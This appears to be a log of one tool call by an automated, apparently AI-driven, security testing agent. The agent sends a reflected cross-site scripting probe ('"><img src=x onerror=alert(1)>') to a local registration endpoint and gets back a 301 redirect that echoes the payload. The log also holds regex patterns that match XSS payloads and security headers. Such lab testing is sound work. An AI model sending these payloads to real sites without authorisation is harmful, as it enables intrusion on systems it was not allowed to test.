# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Call ID**: 3ELKchwGaX2A0VvjVfgtAvKA0oz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <img
method: GET
query-params: name="><img src=x onerror=alert(1)>&password=testpass1234
redirect-times: 0
regexp-match: <img src=x onerror=alert\(1\)>|<script>alert\(document\.domain\)</script>|Content-Security-Policy|X-XSS-Protection
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32790/accounts/register/step1)
[info] request packet (267 bytes):
GET /accounts/register/step1?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&password=testpass1234 HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32790 is open
[info] dns: 165ns, connect: 168.001µs, server: 12.586564ms, total: 13.424956ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:267] saved to /home/djx/yakit-projects/temp/http-request-2939015915.txt
[info] response packet [size:383] saved to /home/djx/yakit-projects/temp/http-response-2537951215.txt
[info] response packet (383 bytes):
HTTP/1.1 301 Moved Permanently
Date: Thu, 28 May 2026 07:14:50 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step1/?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&password=testpass1234
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Connection: close


[info] searching keyword pattern: <img
[info] searching regexp pattern: <img src=x onerror=alert\(1\)>|<script>alert\(document\.domain\)</script>|Content-Security-Policy|X-XSS-Protection
``````````

## STDERR

(empty)
